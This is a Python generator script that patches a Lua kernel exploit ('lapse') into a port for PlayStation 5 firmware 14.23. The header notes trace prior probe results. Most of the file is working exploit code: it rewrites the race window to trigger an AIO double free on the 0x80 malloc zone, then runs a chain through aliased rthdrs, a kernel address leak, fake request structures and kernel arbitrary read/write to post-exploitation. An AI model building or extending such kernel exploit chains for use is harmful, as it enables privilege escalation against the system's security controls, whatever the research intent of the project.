"""Generate N22: lapse FULL CHAIN port to 14.23 — verbatim except the
suspend machinery, which N19/N20 pinned as the wedge cause.

Surgical edits on the verbatim lapse.lua body:
1. wait_for -> wait_for_bounded (both race_one sites)
2. race_one: replace [suspend chain .. return nil/end] wholesale with
   the no-freeze window trigger:
     - unblock worker via pipe byte (verbatim mechanism)
     - main yields 200x (worker enters delete -> sleeps in soclose
       for the linger seconds = the window)
     - TCP telemetry only (no poll: N19/N20 wedge lived in the poll
       while a frozen thread held kernel state; the race does not
       need the poll — the 3s timer IS the window gate)
     - main delete UNCONDITIONAL (N10: a re-delete on a finished id
       is the safe double-STATUS noop; if the worker sleeps inside
       the window, both threads reach free_queue_entry = the bug)
     - bounded deletion_signal wait; sce_errs readout; return nil
3. double_free_reqs2: post-loop alias check ONCE (make_aliased_rthdrs
   over the whole 64-socket pool) instead of erroring per attempt
4. NUM_RACES 100 -> 12; linger 1s -> 3s (wider timing budget)
5. Everything else verbatim: grooming, evf leak (N18: alive),
   double_free_reqs1, make_kernel_arw, post_exploitation, kexploit().

Known risks (documented in header): alias detection depends on the
UDPv6 rthdr marker roundtrip, whose 14.23 shape is untested (N17 only
sampled a RAW socket); make_kernel_arw targets the 14.10 pool struct.
Both failures are informative: the capture names the stage.

Output: probes/phase24_jail_pfs/n22_port_race.lua
"""
import pathlib
import re

SRC = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\lapse.lua')
OUT = pathlib.Path(r'E:\Proyectos\WIP\PS5-1410\PS5-14.10-Research\probes\phase24_jail_pfs\n22_port_race.lua')

text = SRC.read_text(encoding='utf-8')
lines = text.splitlines()
while lines and lines[-1].strip() == '':
    lines.pop()
assert lines[-1].strip() == 'kexploit()'
lines.pop()
BODY = '\n'.join(lines)

# --- edit 1: bounded waits ---
for old in ('    wait_for(ready_signal, 1)', '    wait_for(deletion_signal, 1)'):
    assert old in BODY, old
BODY = BODY.replace('    wait_for(ready_signal, 1)',
                    '    wait_for_bounded(ready_signal, 1, "ready")')
BODY = BODY.replace('    wait_for(deletion_signal, 1)',
                    '    wait_for_bounded(deletion_signal, 1, "deletion")')

# --- edit 2: race_one core replacement (suspend chain through return nil) ---
pat = re.compile(r'    local suspend_chain = ropchain\(\)[\s\S]*?    return nil\nend')
matches = pat.findall(BODY)
assert len(matches) == 1, f'suspend..return-nil pattern matches: {len(matches)}'
NEW_CORE = '''    -- [N22-PORT] pipe byte verbatim: this unblocks the worker
    -- (chain: read(pipe) -> aio_multi_delete -> delete_signal=1).
    -- The worker's delete enters free_queue_entry -> fdrop(ar2_file)
    -- -> soclose(): it sleeps there for the linger seconds. THAT
    -- sleep is the window (3s in this port).
    syscall.write(pipe_write_fd, pipe_buf, 1)
    for _yi = 1, 200 do syscall.sched_yield() end
    printf("[N22] worker unblocked tid %s, main entering window", hex(thr_tid))

    -- TCP telemetry only; no AIO poll (the N19/N20 wedge locus)
    local info_buf = memory.alloc(0x100)
    local info_size = gsockopt(tcp_sd, IPPROTO_TCP, TCP_INFO, info_buf, 0x100)
    local tcp_state = memory.read_byte(info_buf):tonumber()
    print("[N22] tcp state: " .. hex(tcp_state))

    -- main delete: unconditional. If the worker is asleep inside the
    -- delete window, both threads reach free_queue_entry -> double
    -- free on the 0x80 malloc zone (the 14.10-family bug). If the
    -- worker already completed, this is the N10-verified safe
    -- double-STATUS noop.
    aio_multi_delete(request_addr, 1, sce_errs)
    print("[N22] main delete fired")

    wait_for_bounded(deletion_signal, 1, "deletion")

    local err_main_thr = memory.read_dword(sce_errs)
    local err_worker_thr = memory.read_dword(sce_errs+4)
    printf("[N22] sce_errs: %s %s", hex(err_main_thr), hex(err_worker_thr))

    return nil
end'''
BODY = pat.sub(NEW_CORE, BODY)

# --- edit 3: double_free_reqs2 tail: post-loop single alias check ---
OLD_TAIL = '    error("failed aio double free")\nend'
assert OLD_TAIL in BODY
NEW_TAIL = '''    -- [N22-PORT] single alias check after the bounded attempt loop:
    -- every landed double-free contributes one undeleted request;
    -- make_aliased_rthdrs finds the aliased marker pair across the
    -- full 64-socket rthdr pool once, instead of per attempt.
    print("[N22] post-loop alias check (make_aliased_rthdrs)")
    return make_aliased_rthdrs(sds)
end'''
BODY = BODY.replace(OLD_TAIL, NEW_TAIL)

# --- edit 4: bounds ---
assert 'NUM_RACES = 100' in BODY
BODY = BODY.replace('NUM_RACES = 100', 'NUM_RACES = 12')

OLD_LINGER = 'memory.write_dword(linger_buf+4, 1) -- l_linger - how many seconds to linger for'
assert OLD_LINGER in BODY
BODY = BODY.replace(OLD_LINGER,
    'memory.write_dword(linger_buf+4, 3) -- [N22-PORT] 3s linger = window width')

# --- header + driver ---
HEADER = """\
-- CRASH_CLASS: RISKY
-- PROBE N22: lapse FULL CHAIN port to 14.23 — the no-freeze race
--
-- prior art:
--   results/phase24_jail_pfs/n19_race_14_23_20261202.txt +
--   .../n20_poll_bisect_14_23_20261202.txt — the wedge locus (sys 664
--     poll while a suspended thread holds kernel state inside the
--     delete window)
--   .../n21_interlock_14_23_20261202.txt — the same delete window is
--     pollable AND deleteable when nobody is frozen; worker completed
--     cleanly; process survived
--   .../n18_evf_mask_14_23_20261202.txt — evf family + ENLARGE alive
--   .../n10_aio_family_14_23_20261202.txt — re-delete = safe
--     double-STATUS noop (unconditional main delete justification)
--   probes/phase24_jail_pfs/lapse.lua — verbatim machinery source
--
-- The ONLY logic change vs lapse: the suspend machinery in race_one
-- is replaced by yields + timer-gated unconditional delete + one
-- post-loop alias check. Everything else verbatim down the chain:
-- aliased rthdrs -> evf/rthdr confuse -> kernel addr leak -> fake
-- reqs3 -> double_free_reqs1 -> make_kernel_arw -> post-expl.
--
-- Expected failure stages if 14.23 diverges further (each is a row):
--   alias check fails at make_aliased_rthdrs (rthdr marker shape?)
--   leak fails at confuse evf/rthdr (victim/reclaimer size class?)
--   arw fails at the fake-struct install (14.10 pool struct shifts)
-- Any of those deaths lands with the phase print in-capture: next
-- locus pinned without extra instrumentation.
"""

DRIVER = """


-- ============ N22 DRIVER ==================

function wait_for_bounded(addr, threshold, tag)
    local spins = 0
    while memory.read_qword(addr):tonumber() ~= threshold do
        spins = spins + 1
        if spins >= 400000000 then
            error("wait_for_bounded timeout waiting on " .. tag)
        end
    end
end

print("[N22] driver: full chain, no-freeze race port")
kexploit()
"""

OUT.write_text(HEADER + '\n\n' + BODY + DRIVER, encoding='utf-8')
print(f'written {OUT} ({OUT.stat().st_size} bytes)')
